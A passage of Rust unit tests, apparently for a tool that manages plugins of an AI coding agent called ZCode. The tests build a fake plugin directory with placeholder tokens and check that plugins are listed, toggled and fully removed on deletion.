            "data/github@zcode-plugins-official",
            "data/commit-commands@claude-plugins-official",
        ] {
            std::fs::create_dir_all(storage.join(dir)).unwrap();
        }
        let record = |id: &str, version: &str, scope: &str| {
            let (name, marketplace) = id.split_once('@').unwrap();
            serde_json::json!({
                "id": id, "name": name, "marketplace": marketplace, "version": version,
                "installPath": storage.join("cache").join(marketplace).join(name).join(version),
                "installedAt": "2026-12-28T13:40:26.986Z",
                "updatedAt": "2026-12-28T13:40:26.986Z",
                "scope": scope,
            })
        };
        let write = |path: PathBuf, json: serde_json::Value| {
            std::fs::write(path, json.to_string()).unwrap();
        };
        write(
            storage.join("installed_plugins.json"),
            serde_json::json!({ "version": 1, "plugins": [
                record("github@zcode-plugins-official", "0.1.4", "user"),
                record("commit-commands@claude-plugins-official", "1.0.1", "user"),
                record("team@claude-plugins-official", "1.0.0", "workspace"),
            ] }),
        );
        write(
            storage.join("known_marketplaces.json"),
            serde_json::json!({ "version": 1, "marketplaces": [
                { "id": "zcode-plugins-official", "source": {
                    "source": "url", "url": "https://example.com/marketplace.json" } },
                { "id": "claude-plugins-official", "source": {
                    "source": "github", "repo": "anthropics/claude-plugins-official" } },
            ] }),
        );
        write(
            cli.join("config.json"),
            serde_json::json!({ "plugins": {
                "enabledPlugins": {
                    "github@zcode-plugins-official": true,
                    "pdf@zcode-plugins-official": false,
                },
                "options": { "github@zcode-plugins-official": { "host": "example.com" } },
            } }),
        );
        write(
            cli.join("plugin-secrets.json"),
            serde_json::json!({
                "version": 1,
                "user": {
                    "github@zcode-plugins-official": { "token": "t" },
                    "other@mkt": { "token": "o" },
                },
                "workspaces": { "/work": { "github@zcode-plugins-official": { "token": "w" } } },
            }),
        );
        let store = Store::open(&home.path().join("test.db")).unwrap();
        let adapters: Vec<Box<dyn adapter::AgentAdapter>> = vec![Box::new(
            adapter::zcode::ZcodeAdapter::with_home(home.path().to_path_buf()),
        )];
        (home, Mutex::new(store), adapters)
    }

    fn read_json(path: PathBuf) -> serde_json::Value {
        serde_json::from_str(&std::fs::read_to_string(path).unwrap()).unwrap()
    }

    #[test]
    fn zcode_lists_the_plugins_the_user_installed_and_switches_them_in_its_config() {
        let (home, store, adapters) = zcode_plugin_home();
        let config_file = home.path().join(".zcode/cli/config.json");
        let listed = || {
            let mut rows = rescan(&store, &adapters);
            rows.sort_by(|a, b| a.name.cmp(&b.name));
            rows
        };

        // Not the workspace's plugin, and not the built-in one whose switch
        // sits in the same table.
        let rows = listed();
        let states: Vec<(&str, bool)> = rows.iter().map(|r| (r.name.as_str(), r.enabled)).collect();
        assert_eq!(states, [("commit-commands", false), ("github", true)]);
        assert_eq!(
            rows[0].source.url.as_deref(),
            Some("https://github.com/anthropics/claude-plugins-official")
        );

        let toggle = |id: &str, enabled: bool| {
            crate::manager::toggle_extension_with_adapters(&store.lock(), &adapters, id, enabled)
        };
        toggle(&rows[0].id, true).unwrap();
        toggle(&rows[1].id, false).unwrap();
        assert_eq!(
            read_json(config_file.clone())["plugins"]["enabledPlugins"],
            serde_json::json!({
                "commit-commands@claude-plugins-official": true,
                "github@zcode-plugins-official": false,
                "pdf@zcode-plugins-official": false,
            })
        );

        // With plugins turned off as a whole, ZCode loads none of them.
        let mut config = read_json(config_file.clone());
        config["plugins"]["enabled"] = false.into();
        std::fs::write(&config_file, config.to_string()).unwrap();
        assert!(listed().iter().all(|row| !row.enabled));
        assert!(matches!(
            toggle(&rows[1].id, true),
            Err(HkError::Refused(Refusal::ZcodePluginsOff))
        ));
    }

    #[test]
    fn deleting_a_zcode_plugin_removes_what_zcodes_own_uninstall_removes() {
        let (home, store, adapters) = zcode_plugin_home();
        let cli = home.path().join(".zcode/cli");
        let storage = cli.join("plugins");
        let rows = rescan(&store, &adapters);
        let github = rows.iter().find(|row| row.name == "github").unwrap();

        delete_extension(&store, &adapters, &github.id).unwrap();

        let registry = read_json(storage.join("installed_plugins.json"));
        let ids: Vec<&str> = registry["plugins"]
            .as_array()
            .unwrap()
            .iter()
            .map(|record| record["id"].as_str().unwrap())
            .collect();
        assert_eq!(
            ids,
            [
                "commit-commands@claude-plugins-official",
                "team@claude-plugins-official"
            ]
        );
        assert!(
            !storage
                .join("cache/zcode-plugins-official/github/0.1.4")
                .exists()
        );
        assert!(!storage.join("data/github@zcode-plugins-official").exists());
        assert!(
            storage
                .join("cache/claude-plugins-official/commit-commands/1.0.1")
                .exists()
        );
        assert!(
            storage
                .join("data/commit-commands@claude-plugins-official")
                .exists()
        );
        assert_eq!(
            read_json(cli.join("config.json"))["plugins"],
            serde_json::json!({
                "enabledPlugins": { "pdf@zcode-plugins-official": false },
                "options": {},
            })
        );
        assert_eq!(
            read_json(cli.join("plugin-secrets.json")),
            serde_json::json!({
                "version": 1,
                "user": { "other@mkt": { "token": "o" } },
                "workspaces": {},
            })
        );
        let left: Vec<String> = rescan(&store, &adapters)
            .into_iter()
            .map(|row| row.name)
            .collect();
        assert_eq!(left, ["commit-commands"]);
    }
}
